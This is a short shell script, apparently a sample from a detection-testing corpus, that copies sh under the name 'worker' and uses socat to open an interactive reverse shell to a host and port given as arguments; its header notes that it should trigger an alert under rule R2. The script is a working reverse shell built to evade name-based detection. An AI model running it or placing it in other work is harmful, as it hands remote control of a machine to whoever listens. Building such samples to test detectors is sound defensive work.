#!/bin/sh
# @file socat-renamed-shell.sh
# @brief Socat starts a copy of sh that has another name, on a pair of local sockets, and carries the bytes itself.
# @author Santiago Caicedo
#
# source: socat-exec with the shell copied under another name first, written for this corpus
# mode: reverse-tcp
# needs: socat cp
# expect: alert
# rule: R2
# severity: high

d=$(mktemp -d) || exit 1
cp "$(command -v sh)" "$d/worker" || exit 1
socat "TCP:$1:$2" EXEC:"$d/worker -i"
rm -rf "$d"
